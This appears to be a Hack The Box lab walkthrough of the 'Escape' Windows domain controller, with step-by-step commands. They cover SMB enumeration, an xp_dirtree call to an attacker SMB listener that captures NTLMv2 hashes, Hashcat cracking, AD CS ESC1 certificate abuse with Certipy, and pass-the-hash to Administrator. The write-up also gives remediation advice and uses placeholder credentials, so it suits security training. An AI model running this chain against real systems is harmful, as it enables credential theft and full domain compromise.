# Escape — Hack The Box Walkthrough

A walkthrough of the **Escape** machine on Hack The Box, covering Windows Active Directory reconnaissance, DNS and TLS enumeration, SMB share discovery, Microsoft SQL Server access, NTLMv2 capture through `xp_dirtree`, offline password auditing, WinRM access, SQL Server log analysis, and Active Directory Certificate Services (AD CS) exploitation.

The initial Nmap scan identifies a Windows Server 2019 domain controller in the `sequel.htb` domain, with Microsoft SQL Server exposed. The TLS certificate and LDAP information reveal the domain naming context. Add the discovered hostnames to the local hosts file before continuing with name-based enumeration.

Anonymous SMB enumeration exposes a share containing a SQL Server procedures document. The document includes connection guidance and credentials for a SQL account. Direct command execution through `xp_cmdshell` is denied, so the walkthrough uses SQL Server's `xp_dirtree` functionality to trigger an outbound authentication attempt to an attacker-controlled SMB listener. Responder captures an NTLMv2 challenge-response, which is then audited offline with Hashcat.

The recovered SQL login is used to access the database. Further enumeration of SQL Server logs and a backup file reveals credentials for `Ryan.Cooper`. These credentials provide an Evil-WinRM session and the user flag.

For privilege escalation, the report enumerates the user's privileges and domain membership, then investigates AD CS. Certipy identifies a vulnerable certificate template that allows a low-privileged user to request a certificate with an alternate subject identity. The report also uses Certify to validate the template finding. A certificate is requested for the Administrator identity and authenticated with Certipy, which retrieves the Administrator NTLM hash. Pass-the-hash authentication through Evil-WinRM provides the final Administrator shell and root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, credentials, hashes, and flags are lab-specific. Credentials and hashes visible in the source screenshots are intentionally represented by placeholders in this README.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Escape |
| Difficulty | Medium |
| Operating System | Windows Server 2019 |
| Domain | `sequel.htb` |
| Target IP in report | `10.129.226.227` (HTB instance IP; changes per session) |
| Primary Services | DNS, Kerberos, RPC, SMB, LDAP, Microsoft SQL Server, WinRM |
| Initial Enumeration | Nmap, TLS certificate inspection, SMB |
| Initial SQL Access | SQL login discovered from an SMB document |
| Credential Capture | NTLMv2 via SQL Server `xp_dirtree` |
| Offline Audit | Hashcat |
| Initial Windows User | `Ryan.Cooper` |
| Privilege Escalation | AD CS certificate template misconfiguration (ESC1) |
| AD CS Tools | Certipy, Certify |
| Final Technique | Certificate-based authentication and Pass-the-Hash |
| Final Access | Administrator |

## Scope

The assessment covers network and TLS reconnaissance, local hostname configuration, anonymous SMB enumeration, SQL Server documentation review, SQL authentication, SQL Server command-execution checks, outbound SMB authentication capture, NTLMv2 hash auditing, SQL Server log and backup-file analysis, WinRM access, Windows privilege enumeration, AD CS discovery, certificate-template vulnerability validation, certificate request and authentication, NTLM hash recovery, and final administrative access.

## Objectives

- Identify exposed services and the Active Directory domain.
- Inspect TLS certificates and discover the relevant hostnames.
- Add the target and domain hostnames to the local hosts file.
- Enumerate SMB shares and retrieve the SQL Server procedures document.
- Identify the SQL Server login details described in the document.
- Connect to Microsoft SQL Server and enumerate available functionality.
- Determine whether `xp_cmdshell` is available.
- Use `xp_dirtree` to trigger an outbound SMB authentication attempt.
- Capture and audit the NTLMv2 response with Responder and Hashcat.
- Authenticate to SQL Server using the recovered credential.
- Inspect SQL Server logs and backup files for additional credentials.
- Establish a WinRM session as `Ryan.Cooper`.
- Retrieve the user flag.
- Enumerate user privileges and domain group membership.
- Enumerate AD CS and identify vulnerable certificate templates.
- Validate the certificate-template finding with Certify.
- Request a certificate for the Administrator identity.
- Authenticate with the certificate and retrieve the Administrator NTLM hash.
- Establish an Administrator session and retrieve the root flag.

## Skills & Tools

`Nmap` · `OpenSSL` · `SMBMap` · `smbclient` · `Impacket mssqlclient` · `Microsoft SQL Server` · `xp_cmdshell` · `xp_dirtree` · `Responder` · `NTLMv2` · `Hashcat` · `Evil-WinRM` · `PowerShell` · `Certipy` · `Certify.exe` · `AD CS` · `ESC1` · `Pass-the-Hash`

## Attack Path

```text
Nmap reconnaissance
        |
        v
TLS certificate and domain discovery
        |
        v
Add sequel.htb hostnames to /etc/hosts
        |
        v
Anonymous SMB enumeration
        |
        v
Retrieve SQL Server procedures document
        |
        v
Discover SQL login details
        |
        v
Connect to Microsoft SQL Server
        |
        v
xp_cmdshell execution denied
        |
        v
Use xp_dirtree for outbound SMB authentication
        |
        v
Responder captures NTLMv2 challenge-response
        |
        v
Hashcat offline password audit
        |
        v
Authenticate to SQL Server
        |
        v
Enumerate SQL logs and backup file
        |
        v
Recover Ryan.Cooper credentials
        |
        v
Evil-WinRM as Ryan.Cooper
        |
        v
Retrieve user.txt
        |
        v
Enumerate privileges and AD CS
        |
        v
Identify vulnerable certificate template (ESC1)
        |
        v
Validate with Certify
        |
        v
Request Administrator certificate with Certipy
        |
        v
Authenticate with certificate and obtain NTLM hash
        |
        v
Evil-WinRM pass-the-hash as Administrator
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server 2019 environment and exposes Microsoft SQL Server alongside the usual Active Directory services. The LDAP and TLS information provides the domain context `sequel.htb`.

The initial service scan is important because SQL Server becomes the entry point for credential discovery, while the certificate information helps identify the hostnames required for later enumeration.

![Escape walkthrough evidence 01 — Nmap service and version scan](assets/escape-stage-01.png)

### 2. Add the Discovered Hostnames

The TLS certificate and service output reveal the domain and hostnames used by the environment. Add the relevant records to `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

Example entries (replace the address with the IP assigned to your HTB instance):

```text
<TARGET_IP> sequel.htb dc.sequel.htb
```

Confirm that the names resolve to the target:

```bash
getent hosts sequel.htb dc.sequel.htb
```

![Escape walkthrough evidence 02 — Hostname information from service enumeration](assets/escape-stage-02.png)

The source walkthrough records the local hosts-file entries:

![Escape walkthrough evidence 03 — /etc/hosts configuration](assets/escape-stage-03.png)

### 3. Inspect the TLS Certificate

Use OpenSSL to connect to the SQL Server TLS endpoint and inspect its certificate:

```bash
openssl s_client -connect <TARGET_IP>:1433 -showcerts
```

The certificate information provides additional confirmation of the domain and host naming. Certificate subject and alternative-name fields can disclose internal naming conventions even when the service is not intended to be accessed through a public web interface.

![Escape walkthrough evidence 04 — TLS certificate inspection](assets/escape-stage-04.png)

## SMB Enumeration and SQL Server Discovery

### 4. Enumerate SMB Shares

Use SMBMap to test anonymous access:

```bash
smbmap -H <TARGET_IP> -u 'anonymous' -p ''
```

The report identifies the available shares and read permissions. The `Public` share is readable and contains a document related to SQL Server procedures.

![Escape walkthrough evidence 05 — Anonymous SMB share enumeration](assets/escape-stage-05.png)

### 5. Retrieve the SQL Server Procedures Document

Connect to the `Public` share:

```bash
smbclient //<TARGET_IP>/Public -N
```

List and retrieve the document:

```text
ls
get "SQL Server Procedures.pdf"
```

The document provides guidance for accessing the SQL Server database and includes a SQL login. It also notes that the database should be accessed using SQL Server Authentication rather than Windows Authentication.

Do not publish the recovered SQL password; use a placeholder in public documentation.

![Escape walkthrough evidence 06 — Downloading SQL Server Procedures.pdf](assets/escape-stage-06.png)

### 6. Review the SQL Server Guidance

The document includes a note for newly hired users and identifies the database login intended for the SQL Server. This provides the credentials used for the next stage.

The key finding is that useful database access information is stored in a document readable through the SMB share.

![Escape walkthrough evidence 07 — SQL Server access guidance in the document](assets/escape-stage-07.png)

## SQL Server Enumeration and NTLMv2 Capture

### 7. Connect to Microsoft SQL Server

Use Impacket's `mssqlclient.py` to authenticate to the SQL Server using the login identified in the document:

```bash
impacket-mssqlclient \
  '<SQL_USERNAME>:<SQL_PASSWORD>@<TARGET_IP>'
```

If the document specifies SQL Server Authentication, use the corresponding SQL authentication mode rather than Windows authentication. The report's successful session is shown in the screenshot.

Once connected, review the available SQL client commands:

```text
help
```

![Escape walkthrough evidence 08 — SQL Server interactive session and client commands](assets/escape-stage-08.png)

### 8. Check Whether xp_cmdshell Is Available

The report first attempts to execute a command through `xp_cmdshell`:

```sql
EXEC xp_cmdshell 'whoami';
```

The attempt fails because the SQL login does not have the required permission. This confirms that direct operating-system command execution is not available through this route.

![Escape walkthrough evidence 09 — xp_cmdshell permission denied](assets/escape-stage-09.png)

### 9. Prepare an Outbound SMB Authentication Capture

Since direct command execution is unavailable, the report uses SQL Server's `xp_dirtree` functionality to make the database server access an SMB path controlled by the assessment machine.

Start Responder on the appropriate lab interface:

```bash
sudo responder -I <INTERFACE>
```

Use only an interface reachable from the target and keep the listener restricted to the authorised lab network.

![Escape walkthrough evidence 10 — Responder listener](assets/escape-stage-10.png)

### 10. Trigger the SQL Server SMB Request

From the SQL Server session, request directory enumeration against the listener:

```sql
EXEC master..xp_dirtree '\\<ATTACKER_IP>\test';
```

This causes the SQL Server host to attempt SMB authentication to the supplied network path. Responder can capture the resulting NTLMv2 challenge-response if the environment permits outbound SMB authentication.

![Escape walkthrough evidence 11 — xp_dirtree SMB request](assets/escape-stage-11.png)

### 11. Capture and Audit the NTLMv2 Response

Responder records the NTLMv2 challenge-response. Save the captured value to a file and audit it offline with Hashcat using an appropriate mode and wordlist:

```bash
hashcat -m 5600 <NTLMV2_HASH_FILE> <WORDLIST_PATH>
```

The report shows the captured response and the Hashcat run. The recovered password is not reproduced here.

![Escape walkthrough evidence 12 — Captured NTLMv2 response](assets/escape-stage-12.png)

![Escape walkthrough evidence 13 — Hashcat offline password audit](assets/escape-stage-13.png)

The final output confirms that the password audit succeeds:

![Escape walkthrough evidence 14 — Hashcat result](assets/escape-stage-14.png)

## Initial Windows Access

### 12. Establish a WinRM Session

The recovered credential is used to establish a remote session as `Ryan.Cooper`:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'Ryan.Cooper' \
  -p '<RYAN_COOPER_PASSWORD>'
```

Verify the current identity:

```powershell
whoami
```

The screenshot confirms a successful WinRM session in the `sequel.htb` domain.

![Escape walkthrough evidence 15 — Evil-WinRM session](assets/escape-stage-15.png)

### 13. Enumerate SQL Server Logs and Backup Files

The report investigates the SQL Server log directory and identifies a backup-related file:

```powershell
Get-ChildItem C:\SQLServer\Logs
```

The backup file contains useful SQL Server configuration and account information. Reviewing the file reveals credentials for the `Ryan.Cooper` account, which are used for the Windows access stage.

The original screenshot includes the file contents and sensitive credential material. Those values are intentionally omitted from this README.

![Escape walkthrough evidence 16 — SQL Server logs and backup file discovery](assets/escape-stage-16.png)

### 14. Review the Backup File for Credentials

Inspect the relevant backup file and identify the account information. This demonstrates the risk of leaving database backups and configuration artifacts accessible to users who do not need them.

The report uses the recovered credentials to authenticate as `Ryan.Cooper`.

![Escape walkthrough evidence 17 — Backup-file contents and credential discovery](assets/escape-stage-17.png)

### 15. Retrieve the User Flag

Navigate to Ryan Cooper's Desktop:

```powershell
cd C:\Users\Ryan.Cooper\Desktop
dir
type user.txt
```

The screenshot confirms that `user.txt` is present and records successful retrieval. The flag value is not repeated in this README.

![Escape walkthrough evidence 18 — User flag retrieval](assets/escape-stage-18.png)

## Active Directory Certificate Services Enumeration

### 16. Enumerate User Privileges and Domain Membership

Review the current account's privileges:

```powershell
whoami /priv
```

Review the account details and group memberships:

```powershell
net user ryan.cooper
```

The report confirms the user's current rights and domain group memberships. No direct local privilege escalation is demonstrated at this point, so the next step is to investigate Active Directory Certificate Services.

![Escape walkthrough evidence 19 — Ryan Cooper privileges and account information](assets/escape-stage-19.png)

### 17. Enumerate AD CS with Certipy

Use Certipy to enumerate certificate authorities and templates:

```bash
certipy find \
  -u 'Ryan.Cooper@sequel.htb' \
  -p '<RYAN_COOPER_PASSWORD>' \
  -dc-ip <TARGET_IP> \
  -stdout
```

The report identifies an enterprise certificate authority and a certificate template with a potentially dangerous enrolment configuration. The template's permissions and subject-name settings indicate an ESC1-style misconfiguration.

![Escape walkthrough evidence 20 — Certipy AD CS enumeration](assets/escape-stage-20.png)

### 18. Review Certificate Authority and Template Details

Inspect the certificate authority and template information returned by Certipy. The output includes template properties, enrolment permissions and the ability to supply an alternate subject identity.

These settings are relevant because a vulnerable template may allow an enrolled user to request a certificate representing a more privileged account.

![Escape walkthrough evidence 21 — Certificate authority and template details](assets/escape-stage-21.png)

### 19. Confirm the Template Vulnerability

The report notes that CrackMapExec did not provide the expected AD CS enumeration, so Certipy and Certify are used to continue the assessment.

The relevant template properties indicate that the template is vulnerable to ESC1: an authorised enrollee can specify an alternate subject identity when requesting a certificate. The report proceeds to validate this condition with Certify.

![Escape walkthrough evidence 22 — AD CS template vulnerability indicators](assets/escape-stage-22.png)

### 20. Validate the Finding with Certify

Upload `Certify.exe` to the target and run its vulnerable-template enumeration:

```powershell
.\Certify.exe find /vulnerable
```

The output identifies the vulnerable certificate template and displays the enrolment and subject-supply properties. This corroborates the Certipy finding.

![Escape walkthrough evidence 23 — Certify vulnerable-template enumeration](assets/escape-stage-23.png)

## Certificate Abuse and Administrator Access

### 21. Request an Administrator Certificate with Certipy

Use Certipy to request a certificate while specifying the Administrator identity as the alternate subject:

```bash
certipy req \
  -u 'Ryan.Cooper@sequel.htb' \
  -p '<RYAN_COOPER_PASSWORD>' \
  -ca '<CERTIFICATE_AUTHORITY_NAME>' \
  -target 'sequel.htb' \
  -template '<VULNERABLE_TEMPLATE>' \
  -upn 'administrator@sequel.htb'
```

The report shows a successful certificate request and saves the certificate and private key locally. The exact CA and template names should be taken from the enumeration output for the current lab instance.

![Escape walkthrough evidence 24 — Certipy certificate request](assets/escape-stage-24.png)

### 22. Authenticate with the Certificate and Retrieve the NTLM Hash

Use the issued certificate to authenticate:

```bash
certipy auth \
  -pfx administrator.pfx \
  -dc-ip <TARGET_IP>
```

Certipy uses the certificate to obtain a Kerberos authentication context and retrieves the Administrator NTLM hash. The hash is intentionally omitted from this README.

![Escape walkthrough evidence 25 — Certipy authentication and Administrator hash retrieval](assets/escape-stage-25.png)

### 23. Establish the Final Administrator Session

Use the recovered NTLM hash for pass-the-hash authentication through Evil-WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'Administrator' \
  -H '<ADMINISTRATOR_NTLM_HASH>'
```

Verify the identity:

```powershell
whoami
```

The report confirms a successful Administrator session.

![Escape walkthrough evidence 26 — Administrator Evil-WinRM session and root flag](assets/escape-stage-26.png)

### 24. Retrieve the Root Flag

From the Administrator session, navigate to the Desktop and retrieve the root flag:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final evidence confirms successful administrative access and root flag retrieval. The flag value is not repeated in this README.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| SQL Server access details exposed in an SMB-readable document | High | Enables access to the database service |
| SQL Server can initiate outbound SMB authentication through `xp_dirtree` | High | Allows an attacker to capture an NTLMv2 challenge-response |
| NTLMv2 password is susceptible to offline auditing | High | Enables recovery of a reusable account password |
| SQL Server logs or backup files expose account credentials | Critical | Enables Windows account compromise |
| AD CS certificate template permits alternate subject identity (ESC1) | Critical | Allows a low-privileged enrollee to request a certificate for a privileged identity |
| Administrator certificate can be used for authentication | Critical | Enables retrieval of privileged authentication material |
| Administrator NTLM hash recovered | Critical | Enables pass-the-hash authentication |
| Administrator access obtained | Critical | Demonstrates full compromise of the host |

## Remediation Recommendations

- Restrict access to SMB shares and review anonymous or broadly readable content.
- Remove SQL Server credentials from documents stored on shared folders.
- Use dedicated SQL service identities and strong, unique credentials.
- Disable or restrict unnecessary SQL Server features and stored procedures.
- Restrict SQL Server outbound SMB connections to approved destinations.
- Monitor SQL Server for suspicious use of `xp_dirtree` and outbound authentication attempts.
- Prefer managed service accounts or a secrets manager over static credentials.
- Do not store plaintext passwords in SQL Server logs, backup files or configuration artifacts.
- Restrict access to database backups and apply encryption at rest.
- Rotate credentials exposed through logs, backups or captured NTLMv2 responses.
- Use long, unique passwords and prevent password reuse.
- Review AD CS certificate templates for ESC1 conditions.
- Disable enrollee-supplied subject names unless strictly required.
- Restrict certificate enrolment rights to approved security groups.
- Review certificate templates for dangerous EKUs, enrolment permissions and subject-name flags.
- Monitor certificate requests for unusual subject identities and privileged UPNs.
- Audit and remove unnecessary AD CS templates and permissions.
- Protect certificate private keys and revoke certificates issued through vulnerable templates.
- Reduce NTLM use where feasible and deploy protections against credential theft and pass-the-hash.
- Monitor privileged account authentication and remote WinRM access.

## References

- [Hack The Box — Escape](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [OpenSSL Documentation](https://docs.openssl.org/)
- [SMBMap](https://github.com/ShawnDEvans/smbmap)
- [Impacket](https://github.com/fortra/impacket)
- [Responder](https://github.com/lgandx/Responder)
- [Hashcat](https://hashcat.net/hashcat/)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [Certipy](https://github.com/ly4k/Certipy)
- [Certify](https://github.com/GhostPack/Certify)
- [SpecterOps — Certified Pre-Owned: AD CS](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [MITRE ATT&CK — Steal or Forge Kerberos Tickets: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)
- [MITRE ATT&CK — Steal or Forge Authentication Certificates](https://attack.mitre.org/techniques/T1649/)

---

*All 26 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order: Nmap scan; hostname details; hosts-file entries; TLS certificate inspection; SMBMap results; SQL Server procedures file retrieval; SQL Server access guidance; SQL interactive session; xp_cmdshell denial; Responder listener; xp_dirtree request; captured NTLMv2 response; Hashcat run; Hashcat result; WinRM session; SQL Server log and backup-file discovery; backup-file credential evidence; user flag; Ryan Cooper privilege and account enumeration; Certipy AD CS enumeration; CA/template details; ESC1 indicators; Certify vulnerable-template validation; Certipy certificate request; certificate authentication and hash retrieval; and final Administrator session/root flag. The source screenshots may contain lab secrets; this README uses placeholders rather than repeating recovered passwords or hashes. Replace the target IP and any environment-specific CA/template values with those discovered in your current HTB instance.*
